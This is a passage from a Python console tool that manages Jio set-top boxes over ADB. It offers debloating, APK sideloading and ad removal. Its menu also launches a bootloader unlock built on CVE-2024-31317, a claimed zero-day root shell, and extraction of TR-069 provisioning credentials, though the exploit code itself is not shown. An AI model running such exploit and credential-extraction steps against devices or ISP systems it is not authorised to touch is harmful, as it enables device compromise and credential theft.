            input("\nPress Enter to return to menu...")
            continue

        elif mode == "5":
            try:
                import install_all_apks
                install_all_apks.main()
            except Exception as e:
                print(f"{RED}[!] Error during batch installation: {e}{NC}")
            input("\nPress Enter to return to menu...")
            continue

        elif mode == "6":
            try:
                import root_and_bootloader
                root_and_bootloader.main()
            except Exception as e:
                print(f"{RED}[!] Error launching Root & Bootloader workstation: {e}{NC}")
            input("\nPress Enter to return to menu...")
            continue

        elif mode == "7":
            target = resolve_quick_target()
            if target and is_adb_connected(target):
                run_ad_killer(target)
            else:
                print(f"{RED}[✗] STB is not reachable on ADB ({target}). Please power on STB.{NC}")
            input("\nPress Enter to return to menu...")
            continue

        elif mode == "8":
            target = resolve_quick_target()
            if target and is_adb_connected(target):
                manage_jiostore_apps(target)
            else:
                print(f"{RED}[✗] STB is not reachable on ADB ({target}). Please power on STB.{NC}")
            input("\nPress Enter to return to menu...")
            continue

        elif mode == "9":
            target = resolve_quick_target()
            if target and is_adb_connected(target):
                configure_remote_hotkeys(target)
            else:
                print(f"{RED}[✗] STB is not reachable on ADB ({target}). Please power on STB.{NC}")
            input("\nPress Enter to return to menu...")
            continue

        elif mode == "10":
            target = resolve_quick_target()
            if target and is_adb_connected(target):
                extract_and_query_credentials(target)
            else:
                print(f"{RED}[✗] STB is not reachable on ADB ({target}). Please power on STB.{NC}")
            input("\nPress Enter to return to menu...")
            continue

        if not target_device or not is_adb_connected(target_device):
            print(f"\n{RED}[✗] Could not establish ADB connection with the STB ({target_device or 'auto'}).{NC}")
            if is_auto:
                break
            input("\nPress Enter to return to menu...")
            continue

        info = get_device_info(target_device)
        print(f"\n{GREEN}{BOLD}════════════════════════════════════════════════════════════════════════{NC}")
        print(f"{GREEN}{BOLD}          TARGET STB CONNECTED & AUTHORIZED:                            {NC}")
        print(f"{GREEN}{BOLD}════════════════════════════════════════════════════════════════════════{NC}")
        print(f"  - Model:           {CYAN}{info['model']} ({info['device']}){NC}")
        print(f"  - Manufacturer:    {info['mfg']}")
        print(f"  - Build ID:        {info['build']}")
        print(f"  - Serial Number:   {info['serial']}")
        print(f"  - Security Patch:  {info['patch']}")
        print(f"{GREEN}{BOLD}════════════════════════════════════════════════════════════════════════{NC}\n")

        # AUTOMATIC POST-PROCESS (if mode 1, 2 or --auto)
        if is_auto or mode in ("1", "2"):
            print(f"{GREEN}[★] Automatically launching 1-Click Repurposing Workflow...{NC}\n")
            run_1click_repurpose(target_device, auto=True)
            if mode == "2" and active_eth_adapter:
                print(f"\n{CYAN}[*] Direct Ethernet Repurposing complete!{NC}")
                ans = input("    Restore Ethernet adapter back to Router DHCP now? [Y/n]: ").strip().lower()
                if ans != "n":
                    try:
                        import direct_ethernet
                        direct_ethernet.restore_ethernet_dhcp(active_eth_adapter)
                        active_eth_adapter = None
                    except Exception:
                        pass
            if is_auto:
                print(f"\n{GREEN}{BOLD}[✓] Process Complete. Exiting.{NC}")
                break
            input("\nPress Enter to return to menu...")
            continue

        # Manual Action Menu (only if user explicitly chose manual mode 2-5)
        while True:
            print(f"{YELLOW}{BOLD}SELECT AN ACTION TO EXECUTE:{NC}")
            print("  [1] 🚀 1-Click Complete Repurposing (Debloat, Launcher, Chromecast, Voice Remote)")
            print("  [2] 🔓 Stage 2: Bootloader Unlock (CVE-2024-31317 + Amlogic ISystemControl HIDL)")
            print("  [3] ⚡ Zero-Day Root Shell & Magisk Boot Dumper (sdknativeservice)")
            print("  [4] 📦 Install Bundled TV Apps & Sideload Center")
            print("  [5] 🧹 Freeze Bloatware & Ads Only")
            print("  [6] 🔄 Revert to Stock Jio Launcher & Services")
            print("  [7] 🛑 Kill Jio TV Pre-Roll Ads & Banners (Settings.Global Patch)")
            print("  [8] 🛍️ JioStore 'Install & Freeze' Workflow (Safe Zee5/SonyLIV)")
            print("  [9] 🎮 Remote Hotkey Remapper (Netflix/Hotstar/Prime Keys)")
            print("  [10] 🔑 Extract TR-069 Credentials Profile")
            print("  [0] Disconnect & Back to Connection Menu")

            act = input("\nEnter Action [0-10, default: 1]: ").strip() or "1"

            if act == "0":
                break
            elif act == "1":
                run_1click_repurpose(target_device, auto=False)
            elif act == "2":
                run_bootloader_unlock(target_device)
            elif act == "3":
                run_root_boot_dumper(target_device)
            elif act == "4":
                all_apks = sorted([f for f in os.listdir(APKS_DIR) if f.lower().endswith(".apk")])
                if "PackageInstaller.apk" in all_apks:
                    all_apks.remove("PackageInstaller.apk")
                    all_apks.insert(0, "PackageInstaller.apk")
                print(f"\n[*] Found {len(all_apks)} APK files in apks/ directory.")
                success_cnt = 0
                for idx, apk in enumerate(all_apks, 1):
                    p = os.path.join(APKS_DIR, apk)
                    size_kb = os.path.getsize(p) // 1024
                    print(f"  [{idx}/{len(all_apks)}] Installing {apk} ({size_kb} KB)...")
                    res = adb(["install", "-r", "-d", "-t", "-g", p], target=target_device, timeout=180)
                    if "success" in res.lower():
                        print(f"      {GREEN}[✓] Success: {apk}{NC}")
                        success_cnt += 1
                    else:
                        print(f"      {YELLOW}[i] Result: {res.strip()}{NC}")
                print(f"\n{GREEN}[✓] APK Installation Finished: {success_cnt}/{len(all_apks)} installed successfully!{NC}")
                for s_pkg in [
                    "io.github.vvb2060.packageinstaller", "com.aurora.store", "cm.aptoidetv.pt",
                    "com.aefyr.sai", "com.github.bndeff.openshelf", "com.spocky.projengmenu", "com.android.packageinstaller"
                ]:
                    adb_shell(f"cmd appops set {s_pkg} REQUEST_INSTALL_PACKAGES allow", target_device)
            elif act == "5":
                for b_pkg in SAFE_DEBLOAT_PACKAGES:
                    adb_shell(f"pm suspend --user 0 {b_pkg}", target_device)
                    adb_shell(f"pm uninstall --user 0 {b_pkg}", target_device)
                print(f"{GREEN}[✓] Bloatware frozen.{NC}")
            elif act == "6":
                print("Restoring stock launcher and apps...")
                for s in [
                    "com.jio.media.stb.ondemand.home",
                    "com.jio.media.stb.ondemand",
                    "com.iwedia.ui.rjio.launcher.reliance",
                    "com.jio.media.stblauncher",
                    "com.jio.jiolauncher",
                    "com.google.android.tvlauncher"
                ]:
                    adb_shell(f"cmd package install-existing {s}", target_device)
                    adb_shell(f"pm enable {s}", target_device)
                for b_pkg in SAFE_DEBLOAT_PACKAGES:
                    adb_shell(f"cmd package install-existing {b_pkg}", target_device)
                    adb_shell(f"pm enable {b_pkg}", target_device)
                adb_shell("cmd uimode night no", target_device)
                adb_shell("settings put secure ui_night_mode 1", target_device)
                print(f"{GREEN}[✓] Restored to stock Jio configuration.{NC}")
            elif act == "7":
                run_ad_killer(target_device)
            elif act == "8":
                manage_jiostore_apps(target_device)
            elif act == "9":
                configure_remote_hotkeys(target_device)
            elif act == "10":
                extract_and_query_credentials(target_device)

            input("\nPress Enter to continue...")

if __name__ == "__main__":
    main()
